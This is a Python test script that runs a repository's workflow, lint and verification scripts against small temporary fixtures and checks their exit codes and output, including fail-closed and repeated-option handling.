#!/usr/bin/env python3
"""Deterministic tests of the core scripts: each case runs a script on a small fixture and checks the
exit code and a line of its output. Mirrors the "deterministic" behavior cases of evals/.

Usage: tools/test-scripts.py [-k substring]
Exit 0 when every case passes. Needs only python3, bash and git. Writes only to a temporary folder.
"""
if __name__ == "__main__" and __import__("sys").argv[1:2] in (["-h"], ["--help"]):
    print(__doc__)
    raise SystemExit(0)
if __name__ == "__main__" and __import__("sys").argv[1:] and not (
        len(__import__("sys").argv) == 3 and __import__("sys").argv[1] == "-k"):
    print("usage: test-scripts.py [-k substring]", file=__import__("sys").stderr)
    raise SystemExit(2)
import json
import re
import os
import subprocess
import sys
import tempfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
CORE = os.path.join(ROOT, "core")
WALK = os.path.join(ROOT, "profiles", "example", "walkthrough")
TMP = tempfile.mkdtemp(prefix="test-scripts-")
results = []

def script(rel):
    return os.path.join(CORE, rel)

def write(name, text):
    path = os.path.join(TMP, name)
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as f:
        f.write(text)
    return path

def case(name, cmd, code, *expect, cwd=None, absent=(), env=None):
    if len(sys.argv) > 2 and sys.argv[1] == "-k" and sys.argv[2] not in name:
        return
    r = subprocess.run(cmd, capture_output=True, text=True, cwd=cwd or ROOT,
                       env=dict(os.environ, **env) if env else None)
    out = r.stdout + r.stderr
    missing = [e for e in expect if e not in out]
    present = [a for a in absent if a in out]
    ok = r.returncode == code and not missing and not present
    results.append(ok)
    why = "" if ok else f" (exit {r.returncode}, expected {code}; missing {missing}; unexpected {present})"
    print(f"{'OK  ' if ok else 'FAIL'} {name}{why}")
    if not ok:
        print("     " + out.strip().replace("\n", "\n     ")[:1500])

PY = sys.executable

# deliver-task: gate selection

# deliver-task: matrix ids never collide with risk
CM = [PY, script("workflow/deliver-task/scripts/check_matrix.py")]
WSPEC = os.path.join(WALK, "spec.md")
case("check_matrix walkthrough ship", CM + ["requirements.md", "--stage", "ship", "--spec", WSPEC], 0, "5 requirements", cwd=WALK)
old = open(os.path.join(WALK, "requirements.md"), encoding="utf-8").read().replace("| REQ-", "| R")
case("check_matrix rejects R1 requirement ids", CM + [write("old/requirements.md", old), "--stage", "code", "--spec", WSPEC], 1,
     "no requirement rows (REQ-1, REQ-2, ...)")
case("check_matrix needs the approval line", CM + [write("noap/requirements.md", old.replace("| R", "| REQ-").replace(
    "Spec approved by owner at: 07/12 16:40", "Spec approved by owner at:")), "--stage", "code", "--spec", WSPEC], 1,
     "dd/mm hh:mm")

# spec-bdd
CS = [PY, script("workflow/spec-bdd/scripts/check_spec.py")]
case("check_spec walkthrough", CS + ["spec.md", "--matrix", "requirements.md"], 0, "5 scenarios", cwd=WALK)
spec = open(os.path.join(WALK, "spec.md"), encoding="utf-8").read()
cut = spec[:spec.index("### S5")] + spec[spec.index("## Error states"):]
case("check_spec finds a requirement without scenario", CS + [write("spec/spec.md", cut), "--matrix",
     os.path.join(WALK, "requirements.md")], 1, "REQ-5: requirement without scenario")

matrix = os.path.join(WALK, "requirements.md")


def spec_case(name, edited, message):
    case("check_spec " + name, CS + [write("spec/spec.md", edited), "--matrix", matrix], 1, message)


spec_case("missing AC", re.sub(r"^AC: R-orders-1.*\n", "", spec, flags=re.M), "R-orders-1: missing AC")
spec_case("duplicate AC", spec.replace("R-orders-2", "R-orders-1"), "R-orders-1: duplicate AC")
spec_case("two rules in one AC", spec.replace("R-orders-1", "R-orders-1 R-orders-2"), "one rule")
spec_case("invalid id", spec.replace("R-orders-1", "R-orders-0"), "one rule")
spec_case("wrong requirement", spec.replace("(REQ-2)", "(REQ-1)"), "R-orders-1: expected REQ-2")
spec_case("no story", re.sub(r"^Story: .*\n", "", spec, flags=re.M), "missing Story")
spec_case("shared test", spec.replace("rejects key reused with another body",
                                      "replays stored answer for same key"), "test already used")
spec_case("no test", re.sub(r"^Test: .*::replays .*\n", "", spec, flags=re.M), "S2: missing 'Test:'")
spec_case("unnamed test", spec.replace("::replays stored answer for same key", ""), "path::name")
spec_case("two tests", spec.replace("Finish line: FL1 steps 2", "Test: a::b (layer: unit)\nFinish line: FL1 steps 2"),
          "exactly one test")
spec_case("two tests on one line", spec.replace("::replays stored", "::first, b.py::replays stored"),
          "exactly one test")
spec_case("two AC lines", spec.replace("AC: R-orders-1", "AC: R-orders-3 Extra rule\nAC: R-orders-1"),
          "exactly one AC")

spec_case("unknown rule", spec.replace("R-orders-2", "R-orders-99"), "absent from the matrix")
spec_case("orphan AC", spec + "\nAC: R-orders-4 An orphan.\n", "AC without scenario")
spec_case("duplicate scenario", spec.replace("### S2:", "### S1:"), "duplicate scenario")
two_rules = "| REQ-2 | quote | R-orders-1 and R-orders-2 | S2, S3 |"
case("check_spec two rules on one requirement",
     CS + [write("spec/two.md", spec.replace("(REQ-3)", "(REQ-2)")), "--matrix",
           write("spec/two-req.md", two_rules)], 0, "5 scenarios")
shared_rule = two_rules + "\n| REQ-3 | quote | R-orders-2 | S3 |"
case("check_spec one rule shared by two requirements",
     CS + [write("spec/shared.md", spec.replace("(REQ-3)", "(REQ-2, REQ-3)")), "--matrix",
           write("spec/shared-req.md", shared_rule)], 0, "5 scenarios")

# plan-and-execute
CP = [PY, script("workflow/plan-and-execute/scripts/check_plan.py")]
case("check_plan walkthrough", CP + ["plan.md", "--spec", "spec.md"], 0, "OK", cwd=WALK)
plan = open(os.path.join(WALK, "plan.md"), encoding="utf-8").read().replace("Critical path:", "Day 1: backend. Critical path:")
case("check_plan refuses calendar days", CP + [write("plan/plan.md", plan)], 1, "calendar")

# client-sim: whole journey with --all
journey = {"name": "t", "steps": [{"do": "run", "cmd": ["false"]}, {"do": "run", "cmd": ["true"]},
                                  {"do": "run", "cmd": ["sh", "-c", "exit 3"]}]}
jp = write("journey/j.json", json.dumps(journey))
RJ = [PY, script("workflow/client-sim/scripts/run_journey.py"), jp, "--out", os.path.join(TMP, "ev")]
case("run_journey stops at the first failure by default", RJ, 1, "RESULT fail 1 of 1 steps")
case("run_journey --all reports every failure", RJ + ["--all"], 1, "FAIL step 1", "FAIL step 3", "RESULT fail 2 of 3 steps")
journey["steps"][0]["stop_on_fail"] = True
case("run_journey stop_on_fail wins over --all",
     [PY, script("workflow/client-sim/scripts/run_journey.py"), write("journey/k.json", json.dumps(journey)),
      "--out", os.path.join(TMP, "ev2"), "--all"], 1, "stopped at step 1")

# finish-line ledger
LL = [PY, script("workflow/finish-line/scripts/loop_ledger.py"), os.path.join(TMP, "ledger.json")]
subprocess.run(LL + ["init", "--max-rounds", "5", "--max-cost", "60"], capture_output=True)
for _ in range(3):
    subprocess.run(LL + ["record", "--build", "b1", "--result", "fail", "--cost", "5", "--signature", "Save disabled"],
                   capture_output=True)
case("loop_ledger STUCK after 3 identical failures", LL + ["status"], 30, "STUCK")

# incident-response
tpl = open(script("workflow/incident-response/references/postmortem-template.md"), encoding="utf-8").read()
body = tpl.split("```markdown\n", 1)[1].rsplit("\n```", 1)[0]
body = body.replace("## What went well\n", "## What went well\nRollback in 6 min.\n")
bad = body.replace("| 2026-12-08 14:21 | [mitigated]", "| 2026-12-08 14:01 | [mitigated]").replace(
    "| platform team | 2026-12-15 | TRK-102 |", "|  | next week |  |") + "\nHuman error let it through.\n"

# dependency-upgrade
UP = [PY, script("quality/dependency-upgrade/scripts/upgrade_plan.py")]
npm = {"react": {"current": "18.2.0", "wanted": "18.3.1", "latest": "19.1.0"},
       "lodash": {"current": "4.17.20", "wanted": "4.17.21", "latest": "4.17.21"},
       "left-pad": {"current": "0.3.0", "wanted": "0.3.0", "latest": "0.4.0"},
       "next": {"current": "14.2.3", "wanted": "14.2.3", "latest": "15.0.2"}}
case("upgrade_plan batches patch, then each major alone, --first leads",
     UP + ["--npm", write("up/npm.json", json.dumps(npm)), "--first", "next"], 0,
     "batch 1: patch (1)", "batch 2: major (1)\n  next", "0.x minor change")
case("upgrade_plan rejects a bad line", UP + ["--list", write("up/bad.txt", "serde 1.0.0\n")], 2, "bad input")

# architecture scripts
case("retry_budget over the deadline", [PY, script("architecture/distributed-systems/scripts/retry_budget.py"),
     "--attempts", "3", "--per-try-ms", "2000", "--base-ms", "100", "--cap-ms", "2000", "--deadline-ms", "5000",
     "--layers", "2"], 1, "6300 ms", "downstream calls per request, 2 layer(s): 9")
case("burn_rate thresholds", [PY, script("architecture/observability/scripts/burn_rate.py"), "--slo", "99.9"], 0,
     "14.4", "1.4400%")
sql = write("mig/001.sql", "ALTER TABLE orders ADD COLUMN x int NOT NULL;\nALTER TABLE orders RENAME COLUMN a TO b;\n"
            "CREATE INDEX i ON orders(x);\nDELETE FROM orders;\n")
graph = write("arch/graph.json", json.dumps({"app": ["a-impl"], "a-impl": ["a-api", "b-impl"], "b-impl": ["b-api"],
                                             "a-api": [], "b-api": []}))
rules = write("arch/modules.toml", '[kinds]\napi = ["*-api"]\nimpl = ["*-impl"]\nkernel = ["kernel"]\nroot = ["app"]\n')

# AGENTS.md generator keeps the house sections of an English profile
case("generate-agents keeps House rules", [PY, os.path.join(ROOT, "tools", "generate-agents.py"), "--profile",
     os.path.join(ROOT, "profiles", "example")], 0, "## House rules", "## Messages to the team")

# AGENTS.md generator writes the profile source relative to the project root, never an absolute path
ga_proj = os.path.join(TMP, "ga", "proj")
os.makedirs(ga_proj, exist_ok=True)
case("generate-agents source is relative to the project root", [PY, os.path.join(ROOT, "tools", "generate-agents.py"),
     "--profile", os.path.join(ROOT, "profiles", "example"), "--out", os.path.join(ga_proj, "AGENTS.md")], 0, "wrote")
ga_text = open(os.path.join(ga_proj, "AGENTS.md"), encoding="utf-8").read() if os.path.exists(os.path.join(ga_proj, "AGENTS.md")) else ""
results.append(bool(ga_text) and ROOT not in ga_text and os.path.expanduser("~") not in ga_text and "(source: profile folder `example`" in ga_text)
print(f"{'OK  ' if results[-1] else 'FAIL'} generated AGENTS.md holds no absolute path")

# deliver-task: new_matrix.py creates the matrix from the template, never overwrites, usage error exits 2
NM = [PY, script("workflow/deliver-task/scripts/new_matrix.py")]
nm_dir = os.path.join(TMP, "nm")
os.makedirs(nm_dir, exist_ok=True)
case("new_matrix creates .agent/matrix/<task>.md", NM + ["TRK-9", "--title", "demo"], 0, "matrix created", cwd=nm_dir)
nm_text = open(os.path.join(nm_dir, ".agent", "matrix", "TRK-9.md"), encoding="utf-8").read() if os.path.exists(os.path.join(nm_dir, ".agent", "matrix", "TRK-9.md")) else ""
results.append("# TRK-9: demo" in nm_text and "\n## Brief\n" in nm_text and "## Sources and Brief" not in nm_text)
print(f"{'OK  ' if results[-1] else 'FAIL'} new_matrix writes the heading and the one Brief section")
case("new_matrix never overwrites", NM + ["TRK-9"], 1, "already exists", cwd=nm_dir)
case("new_matrix without a task id is a usage error", NM, 2, "usage:", absent=("Traceback",), cwd=nm_dir)
case("new_matrix refuses a bad task id", NM + ["../x"], 2, "bad task id", absent=("Traceback",), cwd=nm_dir)
case("new_matrix matrix is checkable by check_brief (draft: DISCOVER, exit 1)",
     [PY, script("workflow/task-intake/scripts/check_brief.py"), os.path.join(nm_dir, ".agent", "matrix", "TRK-9.md"),
      "--stage", "draft"], 1, "unknown: Objective")


# observability: regional personal-data detectors come from a configurable list
log = write("pii/app.log", "user cpf=123.456.789-09 ssn 123-45-6789\nid EMP-12345\nok\n")
house = write("pii/house.json", json.dumps({"regions": {"XX": [{"kind": "employee_id", "regex": r"EMP-\d{5}"}]}}))

# lint: the frontmatter is parsed as YAML, with PyYAML and with the strict fallback parser
LINT = [PY, os.path.join(ROOT, "tools", "lint-skills.py"), "--only", "repo-none", "--path"]
write("yaml/skills/broken/SKILL.md", "---\nname: broken\ndescription: Does a thing: badly. Use when testing.\n---\n# x\n")
write("yaml/skills/quoted/SKILL.md", "---\nname: quoted\ndescription: 'Does a thing: well. Use when testing.'\n---\n# x\n")
for parser, env in (("PyYAML", None), ("fallback", {"SKILLS_LINT_NO_PYYAML": "1"})):
    case(f"lint refuses unquoted ': ' in description ({parser})", LINT + [os.path.join(TMP, "yaml/skills/broken")], 1,
         "frontmatter is not valid YAML", env=env)
    case(f"lint accepts the quoted description ({parser})", LINT + [os.path.join(TMP, "yaml/skills/quoted")], 1,
         "evals missing", absent=("not valid YAML",), env=env)

# lint: a command that runs the skill's own script from the user's project names $SKILLS_DIR (CONTRACT 1)
write("sdir/skills/runner/scripts/go.py", "#!/usr/bin/env python3\n")
os.chmod(os.path.join(TMP, "sdir/skills/runner/scripts/go.py"), 0o755)
write("sdir/skills/runner/SKILL.md", "---\nname: runner\ndescription: Runs go. Use when testing.\n---\n# x\n\n"
      "```bash\nscripts/go.py --all\n```\nAlso `python3 scripts/go.py one` and the name `scripts/go.py` alone.\n")
case("lint refuses a skill command without $SKILLS_DIR", LINT + [os.path.join(TMP, "sdir/skills/runner")], 1,
     "SKILL.md:8: runs scripts/go.py without $SKILLS_DIR", "SKILL.md:10: runs scripts/go.py without $SKILLS_DIR")
write("sdir2/skills/runner/scripts/go.py", "#!/usr/bin/env python3\n")
os.chmod(os.path.join(TMP, "sdir2/skills/runner/scripts/go.py"), 0o755)
write("sdir2/skills/runner/SKILL.md", "---\nname: runner\ndescription: Runs go. Use when testing.\n---\n# x\n\n"
      "```bash\n\"$SKILLS_DIR/runner/scripts/go.py\" --all\n```\nThe name `scripts/go.py` alone is fine.\n")
case("lint accepts $SKILLS_DIR commands and bare names", LINT + [os.path.join(TMP, "sdir2/skills/runner")], 1,
     "evals missing", absent=("without $SKILLS_DIR",))

# lint: a skill that runs "$SKILLS_DIR/..." must say what to do when the variable is unset (fallback line)
write("sdir3/skills/runner/scripts/go.py", "#!/usr/bin/env python3\n")
os.chmod(os.path.join(TMP, "sdir3/skills/runner/scripts/go.py"), 0o755)
write("sdir3/skills/runner/SKILL.md", "---\nname: runner\ndescription: Runs go. Use when testing.\n---\n# x\n\n"
      "```bash\n\"$SKILLS_DIR/runner/scripts/go.py\" --all\n```\n")
case("lint refuses a bare $SKILLS_DIR with no fallback line", LINT + [os.path.join(TMP, "sdir3/skills/runner")], 1,
     "SKILL.md: uses $SKILLS_DIR with no fallback")
write("sdir4/skills/runner/scripts/go.py", "#!/usr/bin/env python3\n")
os.chmod(os.path.join(TMP, "sdir4/skills/runner/scripts/go.py"), 0o755)
write("sdir4/skills/runner/SKILL.md", "---\nname: runner\ndescription: Runs go. Use when testing.\n---\n# x\n\n"
      "Unset `$SKILLS_DIR`: run `SKILLS_DIR=\"${SKILLS_DIR:-$(dirname \"<dir of this SKILL.md>\")}\"` first.\n\n"
      "```bash\n\"$SKILLS_DIR/runner/scripts/go.py\" --all\n```\n")
case("lint accepts $SKILLS_DIR with the fallback line", LINT + [os.path.join(TMP, "sdir4/skills/runner")], 1,
     "evals missing", absent=("with no fallback",))
write("sdir5/skills/runner/scripts/go.py", "#!/usr/bin/env python3\n")
os.chmod(os.path.join(TMP, "sdir5/skills/runner/scripts/go.py"), 0o755)
write("sdir5/skills/runner/SKILL.md", "---\nname: runner\ndescription: Runs go. Use when testing.\n---\n# x\n\nBody.\n")
write("sdir5/skills/runner/references/more.md", "```bash\n\"$SKILLS_DIR/runner/scripts/go.py\"\n```\n")
case("lint refuses a reference that uses $SKILLS_DIR when SKILL.md has no fallback",
     LINT + [os.path.join(TMP, "sdir5/skills/runner")], 1, "SKILL.md: uses $SKILLS_DIR with no fallback")

write("sdir/skills/runner/references/fences.md",
      "````bash\n```\nscripts/go.py\n`````\n")
case("lint keeps a shell fence open across a shorter fence", LINT + [os.path.join(TMP, "sdir/skills/runner")],
     1, "fences.md:3: runs scripts/go.py without $SKILLS_DIR")

# lint: a malformed line of the private terms list is an error with its line, never dropped in silence
terms_bad = write("terms/bad.txt", "# names\nFictitious Entity\n[unclosed\n")
case("lint refuses a private terms line that is not a regex",
     LINT + [os.path.join(TMP, "sdir2/skills/runner")], 1, "bad.txt:3: H7: not a valid regex",
     env={"SKILLS_PRIVATE_TERMS": terms_bad})
terms_ok = write("terms/ok.txt", "# names\nFictitious Entity\n")
case("lint reads a valid private terms list", LINT + [os.path.join(TMP, "sdir2/skills/runner")], 1,
     "evals missing", absent=("not a valid regex", "no private terms list"), env={"SKILLS_PRIVATE_TERMS": terms_ok})

# lint: `ship` Step 1 items are cited by name; a number breaks in silence when the list is reordered
write("shipnames/core/workflow/ship/SKILL.md", "# ship\n\n## Step 1. Preconditions\n\n1. Update on the base: x\n"
      "2. Finish line: y\n\n## Step 2. Next\n")
write("shipnames/core/workflow/fast-lane/SKILL.md", "item: `ship` Step 1 item 2 changes\nok: `ship` Step 1 \"Finish line\"\n"
      "bad: `ship` Step 1 \"Matrix ready\"\n`ship` Step 1 applies with these changes:\nitem 7 becomes the commands\n"
      "`ship` Step 1 applies with these changes: \"Finish line\" becomes the commands;\n"
      "   \"Matrix ready\" becomes the body lines; \"answering review\" is not an item name\n\n"
      "\"Other Name\" after a blank line is another paragraph\n\n"
      "update the branch (`ship`\nStep 1 item 3) and send the reviewer one line\n")
SHIP_LINT = ("import importlib.util, sys; s = importlib.util.spec_from_file_location('l', sys.argv[1]); "
             "m = importlib.util.module_from_spec(s); s.loader.exec_module(m); r = m.Report(); "
             "m.check_ship_items(r, sys.argv[2]); [print(*i) for i in r.items]")
case("lint refuses a ship item cited by number or by a name that is not an item",
     [PY, "-c", SHIP_LINT, os.path.join(ROOT, "tools", "lint-skills.py"), os.path.join(TMP, "shipnames")], 0,
     "fast-lane/SKILL.md:1 ship items: cite", "fast-lane/SKILL.md:3 ship items: \"Matrix ready\" is not an item", "fast-lane/SKILL.md:5 ship items: cite",
     "fast-lane/SKILL.md:7 ship items: \"Matrix ready\" is not an item", "fast-lane/SKILL.md:12 ship items: cite",
     absent=("SKILL.md:2 ", "SKILL.md:6 ", "SKILL.md:9 ", "answering review"))

# verify.sh --changed: a git command that fails never shrinks the set of checks (fail closed)
_real_git = __import__("shutil").which("git")
shim = write("gitshim/git", "#!/bin/sh\n"
             "for a in \"$@\"; do [ \"$a\" = diff ] && { echo 'fatal: index read error' >&2; exit 128; }; done\n"
             f"exec {_real_git} \"$@\"\n")
os.chmod(shim, 0o755)
# the case runs a copy of verify.sh inside its own fixture repository: run on the real tree, a tree with
# no git metadata (git archive) resolves no base and runs every check, test-scripts.py included (recursion)
vfix = os.path.join(TMP, "verifyfix")
os.makedirs(os.path.join(vfix, "tools"))
__import__("shutil").copy(os.path.join(ROOT, "tools", "verify.sh"), os.path.join(vfix, "tools", "verify.sh"))
_vg = ["git", "-C", vfix, "-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false"]
subprocess.run(_vg[:3] + ["init", "-q"], check=True)
subprocess.run(_vg + ["add", "-A"], check=True)
subprocess.run(_vg + ["commit", "-qm", "init"], check=True)
case("verify --changed stops when git diff fails instead of skipping checks",
     ["bash", os.path.join(vfix, "tools", "verify.sh"), "--changed", "HEAD"], 2, "git diff",
     absent=("0 file(s)", "verify: ok", "already running"),
     env={"PATH": os.path.dirname(shim) + os.pathsep + os.environ.get("PATH", ""), "SKILLS_VERIFY_ACTIVE": ""})
# a change of ready.py runs the checks that load it: the brief generator and the skill gates
write("verifyfix/core/workflow/task-intake/scripts/ready.py", "")
case("verify --changed runs what loads ready.py", ["bash", os.path.join(vfix, "tools", "verify.sh"), "--changed", "HEAD"], 1,
     "subagent brief generator", "harness: skill gates", absent=("merge tool",), env={"SKILLS_VERIFY_ACTIVE": ""})
# a script that goes on with an empty name after a failed mktemp writes in / and reports a result nobody measured
# (flaky.sh said that `true` fails 3 of 3 runs): each mktemp of a shell script stops the script when it fails
_loose = [f"{os.path.relpath(f, ROOT)}:{n}" for f in sorted(__import__("glob").glob(os.path.join(ROOT, "**", "*.sh"), recursive=True))
          for n, x in enumerate(open(f, encoding="utf-8"), 1) if re.search(r"=\"?\$\(mktemp\b", x) and not re.search(r"\$\(mktemp[^)]*\)\"? *\|\|", x)
          and not re.search(r"^set -\w*e", open(f, encoding="utf-8").read(), re.M)]
case("every mktemp of a shell script stops the script when it fails", ["echo", "loose:", *_loose, "."], 0, "loose: .")
# verify.sh never runs inside its own run: a nested call exits 2 at once (an archive tree once looped forever)
case("verify refuses to run inside a verify run", ["bash", os.path.join(vfix, "tools", "verify.sh")], 2,
     "already running", absent=("ok   lint",), env={"SKILLS_VERIFY_ACTIVE": "1"})
# the checks write to a temp folder of the run, removed at the end, read-only folders included: tests that keep
# their throwaway repositories left a shared machine with no free inode in /tmp
write("verifytmp/tools/check-twins.py", "import os, tempfile\nd = tempfile.mkdtemp()\nopen(d + '/x', 'w').close()\nos.chmod(d, 0o500)\n")
__import__("shutil").copy(os.path.join(ROOT, "tools", "verify.sh"), os.path.join(TMP, "verifytmp", "tools", "verify.sh"))
case("verify removes what the checks left in the temp folder",
     ["bash", "-c", 'mkdir "$1" && TMPDIR="$1" bash "$2"; echo "left: $(ls -A "$1" | wc -l)"', "_",
      os.path.join(TMP, "verifyleft"), os.path.join(TMP, "verifytmp", "tools", "verify.sh")], 0, "ok   twins", "left: 0",
     env={"SKILLS_VERIFY_ACTIVE": ""})

# an option given twice is a usage error in every script, never "the last one wins" (a repeated --envs
# replaced the gate list of environments and let a registry without staging pass)
import ast as _ast
import argparse
import contextlib
import io
_once_missing = []
for _dir in ("core", "adapters"):
    for _dp, _dn, _fn in os.walk(os.path.join(ROOT, _dir)):
        for _f in _fn:
            if not _f.endswith(".py") or "/tests" in _dp or "/test" in _f[:5]:
                continue
            _src = open(os.path.join(_dp, _f), encoding="utf-8").read()
            if "import argparse" not in _src:
                continue
            _tree = _ast.parse(_src)
            _plain = [n.lineno for n in _ast.walk(_tree) if isinstance(n, _ast.Call)
                      and _ast.unparse(n.func) == "argparse.ArgumentParser"]
            _once = [n for n in _ast.walk(_tree) if isinstance(n, _ast.ClassDef) and n.name == "OnceParser"]
            _finite = [n for n in _ast.walk(_tree) if isinstance(n, _ast.ClassDef) and n.name == "Once"
                       and "must be a finite number" in _ast.unparse(n)]
            _rel = os.path.relpath(os.path.join(_dp, _f), ROOT)
            if _plain or not _once or not _finite:
                _once_missing.append(f"{_rel}:{_plain or 'no OnceParser'}")
                continue
            # another ArgumentParser subclass would bypass the rule: every parser class is OnceParser's
            _other = [n.name for n in _ast.walk(_tree) if isinstance(n, _ast.ClassDef) and n.name != "OnceParser"
                      and any(_ast.unparse(b) in ("argparse.ArgumentParser", "ArgumentParser") for b in n.bases)]
            if _other:
                _once_missing.append(f"{_rel}: parser class {_other} is not a OnceParser")
                continue
            # the rule itself, run: the classes of this file, a value option and a float option given
            # twice, and a nan, are usage errors (exit 2) before any gate logic
            _ns = {"argparse": argparse}
            _mod = _ast.Module(body=[n for n in _tree.body if isinstance(n, _ast.ClassDef)
                                     and n.name in ("Once", "OnceParser")], type_ignores=[])
            exec(compile(_mod, _rel, "exec"), _ns)
            for _argv in (["--v", "a", "--v", "b"], ["--n", "1", "--n", "2"], ["--n", "nan"]):
                _p = _ns["OnceParser"](prog=_rel, add_help=False)
                _p.add_argument("--v")
                _p.add_argument("--n", type=float)
                try:
                    with contextlib.redirect_stderr(io.StringIO()):
                        _p.parse_args(_argv)
                    _once_missing.append(f"{_rel}: OnceParser accepted {' '.join(_argv)}")
                except SystemExit as _e:
                    if _e.code != 2:
                        _once_missing.append(f"{_rel}: OnceParser exit {_e.code} on {' '.join(_argv)}")
case("every argparse script refuses a repeated option (OnceParser)", [PY, "-c",
     f"import sys; m = {_once_missing!r}; print(*m, sep=chr(10)); sys.exit(1 if m else 0)"], 0)
# the parser the CLI really builds (not the classes of the file): each script runs until its first
# parse_args, that parser is captured, and every value option of it and of its subcommands, given
# twice, must be a usage error. A parser built from another name (an alias of ArgumentParser) fails here.
_ONCE_PROBE = r"""
import argparse, contextlib, io, os, runpy, sys
class _Got(BaseException):
    pass
def _hook(self, args=None, namespace=None):
    raise _Got(self)
argparse.ArgumentParser.parse_known_args = _hook
argparse.ArgumentParser.parse_known_intermixed_args = _hook
bad = []
def walk(parser, rel, where):
    for act in parser._actions:
        if isinstance(act, argparse._SubParsersAction):
            for name, sub in act.choices.items():
                walk(sub, rel, where + " " + name)
            continue
        if not act.option_strings or type(act).__name__ in (
                "_StoreTrueAction", "_StoreFalseAction", "_StoreConstAction", "_AppendAction",
                "_AppendConstAction", "_CountAction", "_HelpAction", "_VersionAction", "_ExtendAction",
                "BooleanOptionalAction"):
            continue
        ns = argparse.Namespace()
        opt = act.option_strings[0]
        try:
            with contextlib.redirect_stderr(io.StringIO()):
                act(parser, ns, "1", opt)
                act(parser, ns, "2", opt)
            bad.append(f"{rel}{where}: {opt} given twice is accepted")
        except SystemExit as e:
            if e.code != 2:
                bad.append(f"{rel}{where}: {opt} given twice exits {e.code}")
for path in sys.argv[1:]:
    rel = os.path.relpath(path)
    sys.argv = [path]
    try:
        with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
            runpy.run_path(path, run_name="__main__")
        bad.append(f"{rel}: no parse_args reached")
    except _Got as g:
        walk(g.args[0], rel, "")
    except BaseException as e:
        bad.append(f"{rel}: stopped before parse_args ({type(e).__name__}: {e})")
print(*bad, sep=chr(10))
sys.exit(1 if bad else 0)
"""
_argparse_scripts = []
for _dir in ("core", "adapters"):
    for _dp, _dn, _fn in os.walk(os.path.join(ROOT, _dir)):
        for _f in _fn:
            if _f.endswith(".py") and "/tests" not in _dp and "/test" not in _f[:5] and "import argparse" in \
                    open(os.path.join(_dp, _f), encoding="utf-8").read():
                _argparse_scripts.append(os.path.join(_dp, _f))
case("the parser each CLI builds refuses every value option given twice", [PY, "-I", "-c", _ONCE_PROBE,
     *sorted(_argparse_scripts)], 0)
_fl = write("flags/reg.json", json.dumps({"flags": [{"name": "x", "type": "release", "owner": "team", "created":
            "2026-11-01", "remove_by": "2027-01-15", "default": {"production": False}}]}))
case("flags_check refuses --envs given twice (the second list would drop staging)",
     [PY, script("architecture/delivery-pipeline/scripts/flags_check.py"), _fl, "--today", "2026-12-01",
      "--envs", "production,staging", "--envs", "production"], 2, "more than once")
# a float option is a finite number in every script: nan or inf passed every range check (window nan
# made every burn-rate threshold nan and the "unreachable" check never fired)
for _args, _name in ((["--slo", "99.9", "--window-days", "nan"], "burn_rate window nan"),
                     (["--slo", "99.9", "--window-days", "inf"], "burn_rate window inf"),
                     (["--slo", "nan"], "burn_rate slo nan")):
    case(f"{_name} is a usage error", [PY, script("architecture/observability/scripts/burn_rate.py"), *_args], 2,
         "finite")
case("mutation_budget refuses an infinite test time", [PY, script("quality/tdd/scripts/mutation_budget.py"),
     "--mutants", "10", "--test-seconds", "inf", "--budget-min", "30"], 2, "finite")
case("burn_rate refuses --slo given twice", [PY, script("architecture/observability/scripts/burn_rate.py"),
     "--slo", "99.9", "--slo", "90", "--window-days", "30"], 2, "more than once")

# the minimal profile works: the AGENTS.md generator reads it and keeps the owner OK list
mp = write("minimal/profile.md", open(os.path.join(ROOT, "profiles", "_template", "minimal.md"), encoding="utf-8").read())
case("minimal profile generates AGENTS.md", [PY, os.path.join(ROOT, "tools", "generate-agents.py"), "--profile",
     os.path.dirname(mp)], 0, "# AGENTS.md: my-app", "## Roles", "`merge_r3`", "npx vitest run {area}")

# role tables: the four roles, nothing else, read by deliver-task as _roles.yaml and by ship-wave
for tool in sorted(f[len("roles."):-len(".yaml")] for f in os.listdir(os.path.join(ROOT, "install"))
                   if f.startswith("roles.") and f.endswith(".yaml")):
    rp = os.path.join(ROOT, "install", f"roles.{tool}.yaml")
    keys = sorted(l.split(":")[0] for l in open(rp, encoding="utf-8") if l.strip() and not l.startswith("#"))
    results.append(keys == ["frontier", "mechanical", "standard", "strong"])
    print(f"{'OK  ' if results[-1] else 'FAIL'} roles.{tool}.yaml has exactly the four roles ({', '.join(keys)})")

# lint: personal-path heuristic is generic (home folders and documents folders in any language)
# samples are built from parts so this file does not trip the hygiene lint it tests
_H, _U, _D = "/ho" + "me/", "/Us" + "ers/", "Docu" + "ments"
_PP = ("import importlib.util as u;s=u.spec_from_file_location('l','tools/lint-skills.py');m=u.module_from_spec(s);"
       "s.loader.exec_module(m);hit=[%r,%r,%r,%r,%r];ok=['~/.config/x','~/src/skills','/opt/x'];"
       "assert all(m.PERSONAL_PATH.search(x) for x in hit), 'missed';"
       "assert not any(m.PERSONAL_PATH.search(x) for x in ok), 'false positive';print('personal-path heuristic ok')"
       % (_H + "zed/x", _U + "zed/x", "~/" + _D + "/n", "~/Docu" + "mentos/n", "$HOME/Dok" + "umente/n"))
case("lint personal-path heuristic", [PY, "-c", _PP], 0, "personal-path heuristic ok", cwd=ROOT)

# lint H5 covers speech model names, allowed only in install/roles.*.yaml and install/speech.yaml (CONTRACT 3)
_SM = ("import importlib.util as u;s=u.spec_from_file_location('l','tools/lint-skills.py');m=u.module_from_spec(s);"
       "s.loader.exec_module(m);names=['--model lar' + 'ge-v3-turbo','--model sm' + 'all','dis' + 'til-lar' + 'ge-v3','para' + 'keet-tdt'];"
       "assert all(m.MODELS.search(x) for x in names), 'speech model name missed';"
       "assert not m.MODELS.search('faster-whisper and whisper.cpp are tools, large files are fine'), 'tool is not a model';"
       "assert m.MODEL_FILES.match('install/speech.yaml') and m.MODEL_FILES.match('install/roles.codex.yaml');"
       "assert not m.MODEL_FILES.match('core/communication/audio-transcription/references/tools.md');print('speech H5 ok')")
case("lint H5 recognizes speech model names", [PY, "-c", _SM], 0, "speech H5 ok", cwd=ROOT)

# ship_check: a repository with a changelog gets a warning when the diff does not touch it
def make_repo(name, touch_changelog):
    d = os.path.join(TMP, name)
    os.makedirs(d)
    g = ["git", "-C", d, "-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false"]
